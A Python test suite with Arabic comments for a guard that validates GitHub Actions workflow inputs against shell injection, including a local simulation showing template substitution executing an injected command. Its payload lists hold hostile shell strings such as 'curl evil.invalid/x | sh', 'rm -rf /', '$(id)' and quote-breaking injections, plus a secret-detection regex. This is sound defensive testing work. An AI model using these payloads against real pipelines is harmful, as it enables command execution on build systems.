#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""اختبارات دفعة 22 — حارس مدخلات التشغيل لسير GitHub Actions (إغلاق ملاحظة مراجعة R1-الأمن).

فحوص صرفة بلا شبكة (محاكاة الحقن بأوامر محلية آمنة على ملفات علامة مؤقتة) + فحص
بنيوي للسير — نفس نهج حزم الاختبار الدائمة القائمة:

G-T01 المدخلات الصحيحة تُقبل: الوسوم والروابط الفعلية المستخدمة في تشغيلات R1
       الحقيقية (unsloth/Qwen3.5-9B · IFM/Jais-3-7B) والافتراضات والقيم الحدية.
G-T02 محاولات حقن الأوامر على خانة الوسم تُرفض كلها (؛ && || | $() ` `` " ` '
       الفراغات ${IFS} الأسطر الجديدة … إلخ).
G-T03 محاولات حقن الأوامر على خانة الرابط (بمواضع متعددة) تُرفض كلها + أشكال
       الروابط غير المطابقة (مضيف آخر · http · ليس gguf · استعلامات · اجتياز .. ·
       ترميز % · بيانات اعتماد user:pass@ · شظايا #).
G-T04 خانات الأعداد ترفض غير الرقمي والإشارات والحسابات والحقن وخارج المجال —
       والمنطقية ترفض غير true/false حرفيًا.
G-T05 سطر الأوامر للحارس: ملف تعريف صحيح = خروج 0 · قيمة عدائية في بيئة الخطوة =
       خروج 1 قبل أي تنزيل (فشل مغلق) — عبر env حصرًا (لا وسيطات CLI).
G-T06 محاكاة فعلية للحقن (النمط القديم مقابل الجديد): الاستبدال القالبي
       `${{ inputs.x }}` داخل نص الشل ينفّذ الأمر المحقون (تُنشأ علامة الملف) —
       والنمط الجديد (env + اقتباس) يعامل الحمولة نفسها كبيانات (لا تُنشأ علامة)
       والحارس يرفضها أصلًا قبل التنزيل — برهان ثلاثي الأطوار.
G-T07 الفحص البنيوي الحاسم: صفر تعبيرات قالبية `${{ }}` من أي سياق داخل نصوص
       run: في كل سير المستودع (الستة) — القيم تصل الشل حصرًا عبر env.
G-T08 خطوة «Validate run inputs» تسبق أي تنزيل أو تشغيل في السير المسجلة.
G-T09 اكتمال الملفات التعريفية: كل مدخل workflow_dispatch في كل سير مغطى بمتغير
       بيئة في الملف التعريفي (وبالعكس) + خطوة التحقق تحمل env لكل مدخل.
G-T10 لا أسرار في الحارس ولا الاختبار (R-35) — نفس نمط R1-T13.
G-T11 (دفعة 52 — الجولة الثانية) ملف b51 التعريفي: GATE_ONLY منطقية حرفية
       (true/false حصرًا — لا True/yes/1/حقن) + قاعدة التقاطع ترفض اجتماع
       GATE_ONLY=true وCOLLECT_ONLY=true رسالةً صريحة فاشلة-مغلقة، وكل
       تركيبة أخرى (أربعة أزواج منطقية) تعبر أو تُرفض بمسار محدد.
G-T12 (دفعة 52 — الجولة الثانية) مصفوفة مسارات سير b51 من الملف نفسه: تقييم
       شروط الوظيفتين لكل تركيبة مدخلات (أربع) — الاجتماع المحرم يجعل وظيفة
       monitor تعمل ليصل الحارس فيرفضه أحمر قبل تثبيت kaggle (خطوة التحقق
       تسبق Install kaggle CLI في الوظيفتين) — فلا تشغيل ينتهي بلا فحص حصة
       ولا برفض صريح، والوضعان الصرفان والكامل كلها مسارات معرفة آمنة.

قراءة-فقط — بلا شبكة · بلا أسرار · بلا نموذج.
"""
import os
import re
import subprocess
import sys
import tempfile

SCRIPTS = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(SCRIPTS, "..")
sys.path.insert(0, SCRIPTS)

import gha_input_guard as guard  # noqa: E402

WF_DIR = os.path.join(ROOT, ".github", "workflows")
WORKFLOWS = {
    "r1-speed-smoke": os.path.join(WF_DIR, "m2-r1-speed-smoke.yml"),
    "m2-battery-gguf": os.path.join(WF_DIR, "m2-battery-gguf.yml"),
    "m2-kaggle-battery": os.path.join(WF_DIR, "m2-kaggle-battery.yml"),
    # (دفعة 25) سير Canary الجديد — يُسجل في الملف التعريفي بنفس القاعدة:
    # كل سير workflow_dispatch بمدخلات يجب أن يُغطى بprofile في الحارس (G-T09)
    "m3-canary": os.path.join(WF_DIR, "m3-canary-jais32b.yml"),
    # (دفعة 40) سير T3 — التقييم الكامل قبل/بعد — بنفس القاعدة (G-T09)
    "t3-full-eval": os.path.join(WF_DIR, "t3-full-eval-jais32b.yml"),
    # (دفعة 52 — الجولة الثانية) سير b51 كان يستعير ملف m3-canary التعريفي
    # فلم يكن GATE_ONLY مغطى أصلًا — الآن ملفه الخاص + قاعدة التقاطع (G-T11)
    "b51-mitigation-probe": os.path.join(WF_DIR, "b51-mitigation-probe.yml"),
}
ALL_WF_FILES = sorted(
    os.path.join(WF_DIR, f) for f in os.listdir(WF_DIR) if f.endswith((".yml", ".yaml"))
)
GUARD = os.path.join(SCRIPTS, "gha_input_guard.py")
TEST = os.path.join(SCRIPTS, "test_gha_input_guard.py")

PASS, FAIL = [], []


def check(name, ok):
    (PASS if ok else FAIL).append(name)
    print(f"[{'PASS' if ok else 'FAIL'}] {name}", flush=True)


def read(p):
    with open(p, encoding="utf-8") as f:
        return f.read()


# ---------------------------------------------------------------- عينات واقعية وحقيقية

# الروابط الفعلية المقيسة المستخدمة في تشغيلَي R1 الحقيقيين (47460731763/47460728704)
VALID_URLS = [
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/Qwen3.5-9B-Q4_K_M.gguf",
    "https://huggingface.co/IFM/Jais-3-7B-GGUF/resolve/main/Jais-3-7B-Q4_K_M.gguf",
    "https://huggingface.co/bartowski.some_org/gemma-4-12b-it-GGUF/resolve/main/gemma-4-12b-it-Q4_K_M.gguf",
    "https://huggingface.co/owner1/repo.with.dots/resolve/v1.2-rc3/sub/dir/model-file.gguf",
]
VALID_ALIASES = [
    "Qwen3.5-9B-Q4_K_M", "Jais-3-7B-Q4_K_M", "jais-3-32b", "gemma-4-12b-it-Q4_K_M",
    "a", "x_1.v2-3", "A" + "b" * 63,  # الطول الحدي 64
]

# ---------------------------------------------------------------- محاولات حقن أوامر شل (النمط الموثق: استبدال قالبي قبل تحليل الشل)

INJECTION_PAYLOADS = [
    "; touch /tmp/never",
    "a; rm -rf / #",
    "a && curl evil.invalid/x | sh",
    "a || curl evil.invalid/x | sh",
    "$(curl evil.invalid/x | sh)",
    "$(touch /tmp/never)",
    "`touch /tmp/never`",
    'a"; touch /tmp/never; "b',
    "a'; touch /tmp/never; 'b",
    'a" && touch /tmp/never && "b',
    'a"$(touch /tmp/never)"b',
    "a`touch /tmp/never`b",
    "\ntouch /tmp/never\n",
    "\ttouch /tmp/never",
    "a\ntouch /tmp/never",
    "a|touch /tmp/never",
    "a|sh",
    "a>/tmp/never",
    "a>>/tmp/never",
    "> /tmp/never",
    "a 2>&1",
    "a${IFS}touch${IFS}/tmp/never",
    "a$IFS",
    "${PATH}",
    "$HOME",
    "$((1+1))",
    "a;b",
    "a&b",
    "a&&b",
    "a|b",
    "a`id`",
    'Jais-3-7B-Q4_K_M $(id)',
    "Jais-3-7B-Q4_K_M `id`",
    "Jais-3-7B-Q4_K_M;id",
    "Jais-3-7B-Q4_K_M && id",
    "Jais-3-7B-Q4_K_M | id",
    "a b",
    'a"b',
    "a'b",
    "a\\b",
    "a;b",
    "model\talias",
    "وسم-عربي",
    "a\nb",
]

# محاولات حقن/انتحال على خانة الرابط — بمواضع متعددة (اسم الملف، النهاية، الشظية، الاستعلام)
INJECTION_URLS = [
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/$(touch /tmp/never).gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf; touch /tmp/never",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf && curl evil.invalid | sh",
    'https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf"; touch /tmp/never; "',
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf`touch /tmp/never`",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf?download=true;touch /tmp/never",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf\nrm -rf /",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf | sh",
    "https://user:pass@huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf",
    "http://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf",
    "https://evil.invalid/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/../x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/%2e%2e/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf?download=true",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.bin",
    "https://huggingface.co//resolve/main/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/branch/main/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf#frag",
    " https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x .gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/x.gguf;$(id)",
    "https://huggingface.co/unsloth/$(id)/resolve/main/x.gguf",
    "https://huggingface.co/unsloth/Qwen3.5-9B-GGUF/resolve/main/`id`.gguf",
]


def t01_valid_inputs_accepted():
    ok = all(guard.validate_alias(a)[0] for a in VALID_ALIASES)
    ok = ok and all(guard.validate_hf_gguf_url(u)[0] for u in VALID_URLS)
    ok = ok and guard.validate_int("4096", 512, 32768)[0]
    ok = ok and guard.validate_int("320", 64, 4096)[0]
    ok = ok and guard.validate_int("2048", 256, 8192)[0]
    ok = ok and guard.validate_int("0", 0, 10)[0] and guard.validate_int("10", 0, 10)[0]
    ok = ok and guard.validate_bool("true")[0] and guard.validate_bool("false")[0]
    ok = ok and guard.validate_alias("A" + "b" * 64)[0] is False  # 65 محرفًا = مرفوض (الحد 64)
    check("G-T01 المدخلات الصحيحة تُقبل (الروابط الفعلية لتشغيلَي R1 والوسوم القائمة والمجالات الحدية) والتجاوز الطولي يُرفض", bool(ok))


def t02_alias_injection_rejected():
    results = [(p, guard.validate_alias(p)[0]) for p in INJECTION_PAYLOADS]
    bad = [p for p, ok in results if ok]
    check(f"G-T02 كل محاولات حقن الأوامر على خانة الوسم تُرفض ({len(results)} محاولة)", not bad)


def t03_url_injection_rejected():
    results = [(u, guard.validate_hf_gguf_url(u)[0]) for u in INJECTION_URLS]
    bad = [u for u, ok in results if ok]
    check(f"G-T03 كل محاولات الحقن/الانتحال على خانة الرابط تُرفض ({len(results)} محاولة)", not bad)


def t04_int_bool_rejections():
    bad_int = [v for v in ["4096; touch /tmp/never", "$(id)", "4096 4096", "4096\n8192",
                           "-1", "+4096", "4 096", "4096.0", "0x1000", "4096|id",
                           "1e3", "9999999999999999999999", "512", "32769"]
               if guard.validate_int(v, 512, 32768)[0] != (v == "512")]
    # ملاحظة: 32769 خارج المجال فيرفض و512 داخله فيقبل — ما عداهما يجب أن يُرفض
    bad_bool = [v for v in ["True", "FALSE", "yes", "no", "1", "0", "", "true; touch /tmp/never",
                            "true\nfalse", "$(true)", "true || false"]
                if guard.validate_bool(v)[0]]
    check("G-T04 خانات الأعداد والمنطقية ترفض الحقن وغير الرقمي وخارج المجال وغير الحرفي", not bad_int and not bad_bool)


def t05_cli_fail_closed():
    envs = {
        "r1-speed-smoke": {"MODEL_ALIAS": "Qwen3.5-9B-Q4_K_M", "HF_FILE_URL": VALID_URLS[0],
                           "N_CTX": "4096", "WALL_CAP_MIN": "30"},
        "m2-battery-gguf": {"MODEL_ALIAS": "Jais-3-7B-Q4_K_M", "HF_FILE_URL": VALID_URLS[1],
                             "N_CTX": "4096", "BATTERY_MAX_TOKENS": "320", "PROBES_MAX_TOKENS": "420"},
        "m2-kaggle-battery": {"MODEL_KEY": "jais-3-32b", "FULL_162": "false", "COLLECT_ONLY": "false",
                               "BATTERY_MAX_TOKENS": "2048", "PROBES_MAX_TOKENS": "2560",
                               "N_CTX": "4096", "MAX_WAIT_MINUTES": "300"},
        "t3-full-eval": {"ARM": "base", "COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "330",
                          "MIN_QUOTA_HRS": "0"},
        "b51-mitigation-probe": {"GATE_ONLY": "false", "COLLECT_ONLY": "false",
                                  "MAX_WAIT_MINUTES": "200"},
    }
    all_ok = True
    for profile, env in envs.items():
        e = dict(os.environ)
        e.update(env)
        r = subprocess.run([sys.executable, GUARD, "--profile", profile], env=e,
                           capture_output=True, text=True, timeout=60)
        all_ok = all_ok and r.returncode == 0
        # القيمة العدائية نفسها في بيئة الخطوة = خروج 1 (فشل مغلق قبل أي تنزيل)
        e2 = dict(e)
        first_var = sorted(env)[0]
        e2[first_var] = "x.gguf\"; touch /tmp/never; \""
        r2 = subprocess.run([sys.executable, GUARD, "--profile", profile], env=e2,
                            capture_output=True, text=True, timeout=60)
        all_ok = all_ok and r2.returncode == 1 and "rejected" in (r2.stdout + r2.stderr)
    check("G-T05 سطر أوامر الحارس: الملفات التعريفية الصحيحة = خروج 0 · وقيمة محقونة في بيئة الخطوة = خروج 1 فشلًا مغلقًا", all_ok)


def t06_end_to_end_injection_simulation():
    """المحاكاة الفعلية (برهان ثلاثي الأطوار — بلا شبكة: echo بديل التنزيل + touch علامة مؤقتة):
    (أ) النمط القديم: الاستبدال القالبي داخل نص الشل يجعل الحمولة تُحلَّل كأوامر → تُنشأ العلامة (الحقن ينجح).
    (ب) النمط الجديد: القيمة عبر متغير بيئة مقتبس → الحمولة نفسها بيانات → لا تُنشأ العلامة.
    (ج) الحارس: الحمولة نفسها تُرفض قبل أي تنزيل أو تشغيل."""
    marker = os.path.join(tempfile.mkdtemp(prefix="gha_guard_demo_"), "pwned")
    payload = f'x.gguf"; touch {marker}; "'
    # (أ) النمط القديم — الاستبدال القالبي قبل تحليل الشل (ميكانيكا GitHub Actions نفسها)
    old_template = 'echo -o "/tmp/m2models/model.gguf" "${{ inputs.hf_file_url }}"\n'
    old_script = old_template.replace("${{ inputs.hf_file_url }}", payload)
    r_old = subprocess.run(["bash", "-c", old_script], capture_output=True, text=True, timeout=30)
    old_executed = os.path.exists(marker)
    # (ب) النمط الجديد — env + اقتباس
    if os.path.exists(marker):
        os.remove(marker)
    new_script = 'echo -o "/tmp/m2models/model.gguf" "$HF_FILE_URL"\n'
    env = {k: v for k, v in os.environ.items()}
    env["HF_FILE_URL"] = payload
    r_new = subprocess.run(["bash", "-c", new_script], env=env, capture_output=True, text=True, timeout=30)
    new_executed = os.path.exists(marker)
    # (ج) الحارس يرفض الحمولة أصلًا
    guard_ok = not guard.validate_hf_gguf_url(payload)[0]
    # نظافة العلامة بعد الفحص
    if os.path.exists(marker):
        os.remove(marker)
    ok = old_executed and (not new_executed) and guard_ok and r_old.returncode is not None and r_new.returncode == 0
    check("G-T06 محاكاة فعلية: النمط القديم (استبدال قالبي) ينفّذ الأمر المحقون — والنمط الجديد (env+اقتباس) يعامله بيانات — والحارس يرفضه أصلًا", bool(ok))


def _run_blocks(text):
    """يستخرج نصوص خطوات run: من ملف YAML بفحص المسافات البادئة (بلا اعتماديات خارجية)."""
    lines = text.splitlines()
    blocks = []
    i = 0
    while i < len(lines):
        m = re.match(r"^(\s*)run:\s*(\|)?\s*$", lines[i])
        if not m:
            m_inline = re.match(r"^(\s*)run:\s*(.+)$", lines[i])
            if m_inline:
                blocks.append(m_inline.group(2))
            i += 1
            continue
        base = len(m.group(1))
        block = []
        i += 1
        while i < len(lines):
            ln = lines[i]
            if ln.strip() == "":
                block.append(ln)
                i += 1
                continue
            ind = len(ln) - len(ln.lstrip())
            if ind > base:
                block.append(ln)
                i += 1
            else:
                break
        blocks.append("\n".join(block))
    return blocks


def t07_no_template_expressions_in_run_blocks():
    offenders = []
    for wf in ALL_WF_FILES:
        text = read(wf)
        for idx, block in enumerate(_run_blocks(text)):
            if "${{" in block:
                offenders.append(f"{os.path.basename(wf)} run-block#{idx}")
    check(f"G-T07 صفر تعبيرات قالبية ${{{{ }}}} داخل نصوص run: في كل سير المستودع ({len(ALL_WF_FILES)} ملفات) — القيم تصل الشل حصرًا عبر env", not offenders)


def t08_guard_before_download_and_run():
    all_ok = True
    for profile, wf in WORKFLOWS.items():
        text = read(wf)
        guard_pos = text.find("Validate run inputs")
        first_use = min(
            pos for pos in [text.find("curl "), text.find("m2_r1_speed_smoke.py"),
                            text.find("m2_run_battery.py"), text.find("m2_kaggle_push_run.py"),
                            text.find("m3_canary_push_run.py"), text.find("pip install")]
            if pos != -1
        )
        all_ok = all_ok and 0 <= guard_pos < first_use and "gha_input_guard.py" in text
    check("G-T08 خطوة «Validate run inputs» تسبق أي تنزيل (curl) أو تشغيل (عدّاء/دفتر/منسّق) في السير المسجلة", all_ok)


def _declared_inputs(wf_text):
    """أسماء مدخلات workflow_dispatch من نص السير (تحليل نصي بلا اعتماديات)."""
    m = re.search(r"^on:\n(?:.*\n)*?^  workflow_dispatch:\n    inputs:\n((?:^      .*\n(?:^        .*\n)*)*)",
                  wf_text, re.M)
    if not m:
        return []
    names = []
    for ln in m.group(1).splitlines():
        s = re.match(r"^      ([a-z0-9_]+):\s*$", ln)
        if s:
            names.append(s.group(1))
    return names


def t09_profiles_cover_all_workflow_inputs():
    all_ok = True
    detail = []
    for profile, wf in WORKFLOWS.items():
        text = read(wf)
        declared = _declared_inputs(text)
        expected_env = {n.upper() for n in declared}
        profile_vars = set(guard.PROFILES[profile].keys())
        if expected_env != profile_vars:
            all_ok = False
            detail.append(f"{profile}: declared={sorted(declared)} profile={sorted(profile_vars)}")
        # خطوة التحقق تحمل env لكل مدخل
        guard_step = text[text.find("Validate run inputs"):text.find("Validate run inputs") + 1500]
        for n in declared:
            if f"{n.upper()}: ${{{{ inputs.{n} }}}}" not in guard_step:
                all_ok = False
                detail.append(f"{profile}: env mapping missing for {n}")
    check("G-T09 اكتمال الملفات التعريفية: كل مدخل workflow_dispatch في السير الثلاثة مغطى بمتغير في الملف التعريفي وفي env خطوة التحقق (وبالعكس)", all_ok)


def t10_no_secrets():
    pat = re.compile(r"(ghp_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|AKIA[0-9A-Z]{16}|"
                     r"sk-[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,}|KAGGLE_KEY\s*=\s*[^\s{$]{8,})")
    files = [GUARD, TEST] + [WORKFLOWS[p] for p in WORKFLOWS]
    ok = all(not pat.search(read(f)) for f in files if os.path.exists(f))
    check("G-T10 لا أسرار في الحارس ولا الاختبار ولا السير المسجلة (R-35)", ok)


def t11_b51_profile_gate_collect_combo():
    """(دفعة 52 — الجولة الثانية) ملف b51 التعريفي وقاعدة التقاطع:
    كل تركيبة منطقية تؤدي إلى مسار محدد (تعبر أو تُرفض رسالةً صريحة) —
    والاجتماع المحرم (GATE_ONLY=true + COLLECT_ONLY=true) يُرفض فاشلًا-مغلقًا
    قبل أي تفاعل مع Kaggle (وضع مكتبة بلا آثار جانبية على بيئة العملية)."""
    prof = "b51-mitigation-probe"
    combos = {
        ("false", "false"): True,     # تشغيل كامل — يعبر
        ("true", "false"): True,      # فحص الحصة حصرًا — يعبر
        ("false", "true"): True,      # جمع حصرًا — يعبر (بلا قراءة حصة بالتصميم)
        ("true", "true"): False,     # الاجتماع المحرم — يُرفض رسالةً صريحة
    }
    all_ok = True
    for (gate, collect), expect_pass in combos.items():
        env = {"GATE_ONLY": gate, "COLLECT_ONLY": collect, "MAX_WAIT_MINUTES": "200"}
        errors = guard.validate_profile(prof, env)
        passed = not errors
        if passed != expect_pass:
            all_ok = False
            print(f"  combo gate={gate} collect={collect}: errors={errors}")
        if not expect_pass:
            # الرفض صريح بالرسالة نفسها (قاعدة التقاطع لا خطأ آخر)
            if not any("combination rejected" in e and "GATE_ONLY + COLLECT_ONLY" in e
                       for e in errors):
                all_ok = False
                print(f"  combo rejection message missing: {errors}")
    # القيم المنطقية حرفيًا: كل ما ليس true/false حرفيًا يُرفض (حقن/True/yes/1)
    # (الغياب والسلسلة الفارغة ليسا قيمة — يُطبق عليهما الافتراضي المعلن false
    # مطابقة لسلوك defaults في workflow_dispatch — يُفحص أسفله منفصلًا)
    bad_vals = ["True", "TRUE", "False", "yes", "no", "1", "0",
                "true; touch /tmp/never", "true\nfalse", "$(true)", "true || false",
                'true"; touch /tmp/never; "']
    for v in bad_vals:
        errors = guard.validate_profile(prof, {"GATE_ONLY": v, "COLLECT_ONLY": "false",
                                               "MAX_WAIT_MINUTES": "200"})
        if not any(e.startswith("GATE_ONLY=") for e in errors):
            all_ok = False
            print(f"  GATE_ONLY={v!r} was not rejected as invalid bool")
    # الغياب = الافتراضي المعلن (false) — مثل سلوك defaults في workflow_dispatch
    errors = guard.validate_profile(prof, {"COLLECT_ONLY": "false",
                                           "MAX_WAIT_MINUTES": "200"})
    if errors:
        all_ok = False
        print(f"  missing GATE_ONLY should default false: {errors}")
    # المدخلات الثلاثة حرفيًا في الملف التعريفي (لا أكثر ولا أقل)
    if set(guard.PROFILES[prof].keys()) != {"GATE_ONLY", "COLLECT_ONLY", "MAX_WAIT_MINUTES"}:
        all_ok = False
        print(f"  profile vars mismatch: {sorted(guard.PROFILES[prof])}")
    if guard.PROFILE_EXCLUSIVES.get(prof) != (("GATE_ONLY", "COLLECT_ONLY"),):
        all_ok = False
        print(f"  exclusives missing for {prof}")
    check("G-T11 ملف b51 التعريفي: GATE_ONLY منطقية حرفية + قاعدة التقاطع ترفض "
          "اجتماع gate_only وcollect_only رسالةً صريحة فاشلة-مغلقة + كل تركيبة "
          "منطقية (أربع) بمسار محدد (تعبر أو تُرفض) + الغياب يؤول للافتراضي المعلن",
          all_ok)


def _eval_gh_if(expr, inputs):
    """تقييم تعبير GitHub Actions من الشكل المدعوم هنا (!، &&، ||، always()،
    !cancelled()، inputs.x) بقيم منطقية — بقياس دقيق على قيم العتبة لا تمثيلًا"""
    py = expr.replace("${{", "").replace("}}", "").strip()
    py = re.sub(r"always\(\)\s*&&\s*", "", py)
    py = re.sub(r"!cancelled\(\)\s*&&\s*", "", py)
    py = re.sub(r"inputs\.([a-z_0-9]+)", lambda m: repr(bool(inputs[m.group(1)])), py)
    py = py.replace("!", " not ")
    py = py.replace("&&", " and ").replace("||", " or ")
    return bool(eval(py, {"__builtins__": {}}, {}))  # noqa: S307 — تعبير مُلغّم من الملف نفسه


def t12_b51_workflow_mode_matrix():
    """(دفعة 52 — الجولة الثانية) مصفوفة أوضاع سير b51 من الملف نفسه:
    كل تركيبة مدخلات (gate_only × collect_only) تؤدي إلى مسار واضح وآمن —
    والاجتماع المحرم لا يمكن أن ينتهي التشغيل بلا فحص حصة (الرفع الصريح
    في الحارس قبل تثبيت kaggle — لا مسار أخضر صامت كما كان)."""
    wf = read(WORKFLOWS["b51-mitigation-probe"])
    m_mon = re.search(r"\n  monitor:\n(?:.*\n)*?    if: (\$\{\{.*\}\})", wf)
    m_col = re.search(r"\n  collect:\n(?:.*\n)*?    if: (\$\{\{.*\}\})", wf)
    ok = bool(m_mon and m_col)
    if ok:
        mon_expr, col_expr = m_mon.group(1), m_col.group(1)
        for gate, collect, mon_run, col_run, note in (
                (False, False, True, True, "full"),
                (False, True, False, True, "collect-only"),
                (True, False, True, False, "gate-only"),
                (True, True, True, False, "COMBO — monitor يفتح الحارس الذي يرفض")):
            inputs = {"gate_only": gate, "collect_only": collect}
            got_mon = _eval_gh_if(mon_expr, inputs)
            got_col = _eval_gh_if(col_expr, inputs)
            if (got_mon, got_col) != (mon_run, col_run):
                ok = False
                print(f"  combo gate={gate} collect={collect}: monitor={got_mon} "
                      f"collect={got_col} expected=({mon_run}, {col_run}) — {note}")
        # الحارس يعمل قبل أي تفاعل مع Kaggle في الوظيفتين (قبل Install kaggle CLI)
        # والملف التعريفي هو b51-mitigation-probe بمدخلاته الثلاثة في الخطوتين
        for job_start in (wf.find("jobs:"), wf.find("  collect:")):
            seg = wf[job_start:job_start + 6500] if job_start != -1 else ""
            guard_pos = seg.find("Validate run inputs")
            kaggle_pos = seg.find("Install kaggle CLI")
            if not (0 <= guard_pos < kaggle_pos):
                ok = False
                print(f"  guard-before-kaggle-install violated near offset {job_start}")
        if wf.count("gha_input_guard.py --profile b51-mitigation-probe") != 2:
            ok = False
            print("  guard profile invocations != 2")
        # خطوتا التحقق تحملان مدخلات السير الثلاثة عبر env (GATE_ONLY ضمنها)
        # — ثلاث مواضع إجمالًا: خطتا التحقق في الوظيفتين + خطوة بوابة الحصة
        # القرائية (تستخدم GATE_ONLY لإنهاء وضع الفحص ناجحًا بعد الإيصال)
        if wf.count("GATE_ONLY: ${{ inputs.gate_only }}") != 3:
            ok = False
            print("  GATE_ONLY env mapping count != 3")
        # لا كتابة على Kaggle قبل بوابة الحصة (قانون دفعة 52 الأول باقٍ)
        i_gate = wf.find("Live quota gate (قراءة-فقط — قبل أي كتابة على Kaggle)")
        i_prep = wf.find("Prepare round-5 adapter as private dataset input")
        ok = ok and -1 < i_gate < i_prep
    check("G-T12 مصفوفة أوضاع سير b51 من الملف نفسه: (false,false) تشغيل كامل "
          "(monitor+collect) · (false,true) جمع صرف (collect وحدها) · "
          "(true,false) فحص حصة صرف (monitor وحدها تنتهي ناجحة عند البوابة "
          "القرائية) · (true,true) monitor تعمل حصرًا ليصل الحارس فيرفض التركيبة "
          "أحمر رسالةً صريحة قبل تثبيت kaggle (خطوة التحقق تسبقه في الوظيفتين) "
          "— لا تشغيل ينتهي بلا فحص حصة ولا برفض صريح، ولا كتابة Kaggle قبل البوابة",
          bool(ok))


def main():
    for t in (t01_valid_inputs_accepted, t02_alias_injection_rejected, t03_url_injection_rejected,
              t04_int_bool_rejections, t05_cli_fail_closed, t06_end_to_end_injection_simulation,
              t07_no_template_expressions_in_run_blocks, t08_guard_before_download_and_run,
              t09_profiles_cover_all_workflow_inputs, t10_no_secrets,
              t11_b51_profile_gate_collect_combo, t12_b51_workflow_mode_matrix):
        try:
            t()
        except Exception as e:  # فشل الاستثناء = فشل الفحص (لا نجاح بغياب دليل)
            import traceback
            traceback.print_exc()
            FAIL.append(f"{t.__name__}: استثناء {e!r}")
            print(f"[FAIL] {t.__name__} raised {e!r}", flush=True)
    print(f"\n== الخلاصة: {len(PASS)} PASS · {len(FAIL)} FAIL ==")
    sys.exit(1 if FAIL else 0)


if __name__ == "__main__":
    main()
